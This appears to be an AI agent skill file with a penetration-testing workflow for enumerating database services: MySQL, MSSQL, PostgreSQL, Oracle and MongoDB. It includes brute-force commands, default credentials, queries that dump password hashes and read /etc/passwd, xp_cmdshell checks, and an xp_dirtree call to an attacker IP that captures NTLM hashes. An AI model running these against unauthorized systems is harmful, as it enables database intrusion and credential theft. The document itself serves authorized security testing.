---
name: database-service-enumeration
description: >
  MySQL/MariaDB enumeration (nmap mysql-*, mysql client), MSSQL enumeration
  (nmap ms-sql-*, impacket-mssqlclient), PostgreSQL enumeration, Oracle TNS
  enumeration, MongoDB enumeration, default credentials per DBMS. Use when
  enumerating database services or testing database access.
---

# Database Service Enumeration

## Purpose

Enumerate database management systems across target environments to identify
service versions, test default and weak credentials, extract database metadata,
and discover exposed data. Database services are high-value targets in
penetration testing as they frequently contain sensitive business data,
credentials, and can provide pathways to operating system command execution
through built-in database features.

## Prerequisites

- Network access to common database ports (MySQL 3306, MSSQL 1433/1434,
  PostgreSQL 5432, Oracle 1521, MongoDB 27017)
- Tools installed: nmap, mysql-client, impacket-mssqlclient, psql, sqlplus,
  mongosh/mongo, odat, tnscmd10g, metasploit framework, hydra
- Default credential wordlists for each DBMS
- Understanding of database authentication mechanisms
- Target IP addresses or ranges

## Core Workflow

### Phase 1: Database Service Discovery

Identify hosts running database services across the network.

1. Scan for common database ports:
   ```
   nmap -p 3306,1433,1434,5432,1521,27017,27018,6379,5984,9200,9300 \
     --open -sV -oA db-discovery <target-range>
   ```

2. UDP scan for MSSQL Browser Service:
   ```
   nmap -sU -p 1434 --open --script ms-sql-info <target-range>
   ```

3. Nmap service version detection on database ports:
   ```
   nmap -p 3306,1433,5432,1521,27017 -sV --version-intensity 5 \
     -oN db-versions.txt <target>
   ```

4. MSSQL instance discovery via browser service:
   ```
   nmap -sU -p 1434 --script ms-sql-info -oN mssql-instances.txt <target>
   ```

5. Metasploit MSSQL ping sweep:
   ```
   msfconsole -q -x "use auxiliary/scanner/mssql/mssql_ping; \
     set RHOSTS <target-range>; run; exit"
   ```

### Phase 2: MySQL/MariaDB Enumeration

Enumerate MySQL and MariaDB instances.

1. Nmap MySQL enumeration scripts:
   ```
   nmap -p 3306 --script mysql-info -oN mysql-info.txt <target>
   ```

2. Enumerate MySQL databases (if credentials available):
   ```
   nmap -p 3306 --script mysql-databases \
     --script-args="mysqluser=<user>,mysqlpass=<pass>" <target>
   ```

3. Enumerate MySQL users:
   ```
   nmap -p 3306 --script mysql-users \
     --script-args="mysqluser=<user>,mysqlpass=<pass>" <target>
   ```

4. Enumerate MySQL variables:
   ```
   nmap -p 3306 --script mysql-variables \
     --script-args="mysqluser=<user>,mysqlpass=<pass>" <target>
   ```

5. Test for empty root password:
   ```
   nmap -p 3306 --script mysql-empty-password <target>
   ```

6. MySQL audit script:
   ```
   nmap -p 3306 --script mysql-audit \
     --script-args="mysql-audit.username=<user>,mysql-audit.password=<pass>,mysql-audit.filename=nselib/data/mysql-cis.audit" <target>
   ```

7. Connect with mysql client:
   ```
   mysql -h <target> -u root -p
   mysql -h <target> -u root --password=""
   ```

8. Enumerate databases and tables:
   ```
   mysql -h <target> -u <user> -p<pass> -e "SHOW DATABASES;"
   mysql -h <target> -u <user> -p<pass> -e "SELECT schema_name FROM information_schema.schemata;"
   mysql -h <target> -u <user> -p<pass> -e "SELECT table_name FROM information_schema.tables WHERE table_schema='<db>';"
   ```

9. Extract user privileges:
   ```
   mysql -h <target> -u <user> -p<pass> -e "SELECT user,host,authentication_string FROM mysql.user;"
   ```

10. Check for file read/write capabilities:
    ```
    mysql -h <target> -u <user> -p<pass> -e "SELECT @@secure_file_priv;"
    mysql -h <target> -u <user> -p<pass> -e "SELECT LOAD_FILE('/etc/passwd');"
    ```

### Phase 3: MSSQL Enumeration

Enumerate Microsoft SQL Server instances.

1. Nmap MSSQL information gathering:
   ```
   nmap -p 1433 --script ms-sql-info -oN mssql-info.txt <target>
   ```

2. MSSQL configuration enumeration:
   ```
   nmap -p 1433 --script ms-sql-config \
     --script-args="mssql.username=<user>,mssql.password=<pass>" <target>
   ```

3. Test for empty SA password:
   ```
   nmap -p 1433 --script ms-sql-empty-password <target>
   ```

4. MSSQL brute-force with nmap:
   ```
   nmap -p 1433 --script ms-sql-brute \
     --script-args="userdb=users.txt,passdb=passwords.txt" <target>
   ```

5. Connect with impacket-mssqlclient:
   ```
   impacket-mssqlclient <domain>/<username>:<password>@<target>
   impacket-mssqlclient <domain>/<username>:<password>@<target> -windows-auth
   ```

6. Enumerate databases:
   ```
   impacket-mssqlclient <user>:<pass>@<target> -q "SELECT name FROM sys.databases;"
   ```

7. Check for xp_cmdshell availability:
   ```
   impacket-mssqlclient <user>:<pass>@<target> -q "EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell';"
   ```

8. Enumerate linked servers:
   ```
   impacket-mssqlclient <user>:<pass>@<target> -q "EXEC sp_linkedservers;"
   ```

9. Check user privileges:
   ```
   impacket-mssqlclient <user>:<pass>@<target> -q "SELECT IS_SRVROLEMEMBER('sysadmin');"
   ```

10. NTLM hash capture via MSSQL:
    ```
    # Start Responder first
    responder -I <interface>
    # Then force authentication from MSSQL
    impacket-mssqlclient <user>:<pass>@<target> -q "EXEC master..xp_dirtree '\\\\<attacker-ip>\\share';"
    ```

### Phase 4: PostgreSQL Enumeration

Enumerate PostgreSQL instances.

1. Nmap PostgreSQL enumeration:
   ```
   nmap -p 5432 --script pgsql-brute -oN pgsql-brute.txt <target>
   ```

2. Connect with psql client:
   ```
   psql -h <target> -U postgres -W
   psql -h <target> -U postgres -d template1
   ```

3. List all databases:
   ```
   psql -h <target> -U <user> -c "SELECT datname FROM pg_database;"
   ```

4. Enumerate users and roles:
   ```
   psql -h <target> -U <user> -c "SELECT usename,usesuper FROM pg_user;"
   psql -h <target> -U <user> -c "SELECT rolname,rolsuper,rolcreaterole FROM pg_roles;"
   ```

5. Enumerate tables in a database:
   ```
   psql -h <target> -U <user> -d <database> \
     -c "SELECT table_schema,table_name FROM information_schema.tables WHERE table_schema NOT IN ('pg_catalog','information_schema');"
   ```

6. Check for file read access and server version:
   ```
   psql -h <target> -U <user> -c "SELECT version();"
   psql -h <target> -U <user> -c "SELECT pg_read_file('/etc/passwd',0,1000);"
   ```

### Phase 5: Oracle TNS Enumeration

Enumerate Oracle database services.

1. Oracle TNS listener enumeration:
   ```
   nmap -p 1521 --script oracle-tns-version -oN oracle-tns.txt <target>
   ```

2. TNS listener status with tnscmd10g:
   ```
   tnscmd10g status -h <target> -p 1521
   ```

3. TNS listener version:
   ```
   tnscmd10g version -h <target> -p 1521
   ```

4. Enumerate Oracle SIDs:
   ```
   nmap -p 1521 --script oracle-sid-brute -oN oracle-sids.txt <target>
   ```

5. Oracle SID enumeration with odat:
   ```
   odat sidguesser -s <target> -p 1521
   ```

6. Oracle credential testing with odat:
   ```
   odat passwordguesser -s <target> -p 1521 -d <SID> \
     --accounts-file accounts/accounts_small.txt
   ```

7. Oracle all-in-one enumeration with odat:
   ```
   odat all -s <target> -p 1521 -d <SID> -U <user> -P <pass>
   ```

8. Check for TNS poisoning vulnerability:
   ```
   odat tnspoison -s <target> -p 1521 -d <SID> --test-module
   ```

### Phase 6: MongoDB Enumeration

Enumerate MongoDB instances.

1. Nmap MongoDB enumeration:
   ```
   nmap -p 27017 --script mongodb-info -oN mongodb-info.txt <target>
   ```

2. Nmap MongoDB database listing:
   ```
   nmap -p 27017 --script mongodb-databases -oN mongodb-dbs.txt <target>
   ```

3. Connect with mongosh (no auth):
   ```
   mongosh --host <target> --port 27017
   ```

4. List databases:
   ```
   mongosh --host <target> --eval "db.adminCommand('listDatabases')"
   ```

5. Enumerate collections in a database:
   ```
   mongosh --host <target> <database> --eval "db.getCollectionNames()"
   ```

6. Check authentication status:
   ```
   mongosh --host <target> --eval "db.runCommand({connectionStatus: 1})"
   ```

7. Extract sample documents:
   ```
   mongosh --host <target> <database> --eval "db.<collection>.find().limit(5)"
   ```

8. Check MongoDB server status:
   ```
   mongosh --host <target> --eval "db.serverStatus()"
   ```

## Quick Reference

| DBMS       | Default Port | Default Creds             | Quick Enum Command                     |
|------------|-------------|---------------------------|----------------------------------------|
| MySQL      | 3306        | root:(empty)              | `nmap -p3306 --script mysql-* <target>` |
| MSSQL      | 1433        | sa:(empty/sa)             | `nmap -p1433 --script ms-sql-* <target>` |
| PostgreSQL | 5432        | postgres:postgres         | `psql -h <target> -U postgres`          |
| Oracle     | 1521        | SYS/SYSTEM:oracle/manager | `odat all -s <target> -d <SID>`        |
| MongoDB    | 27017       | (no auth by default)      | `nmap -p27017 --script mongodb-* <target>` |

| Task                        | Command                                           |
|-----------------------------|---------------------------------------------------|
| Multi-DB port scan          | `nmap -p 3306,1433,5432,1521,27017 --open <range>` |
| MySQL empty password        | `nmap -p3306 --script mysql-empty-password <target>` |
| MSSQL client (impacket)     | `impacket-mssqlclient user:pass@<target>`         |
| Oracle SID brute            | `odat sidguesser -s <target>`                     |
| MongoDB no-auth check       | `mongosh --host <target> --eval "db.stats()"`     |

## Constraints

- Always operate within the authorized scope of engagement.
- Database brute-forcing will trigger account lockout; check lockout policies
  before attempting credential testing.
- Avoid modifying or deleting data in production databases.
- Default credential testing should be performed before brute-force attacks.
- MSSQL xp_cmdshell enables OS command execution; only use if explicitly
  authorized for privilege escalation testing.
- Oracle TNS Listener poisoning can disrupt production services; test only
  in controlled environments.
- MongoDB without authentication is a critical finding; document and escalate.
- Large database queries can impact performance; use LIMIT/TOP clauses.
- Extract only sample data needed to demonstrate the finding.
- Document all accessible databases, credentials discovered, and data exposure
  for the engagement report.
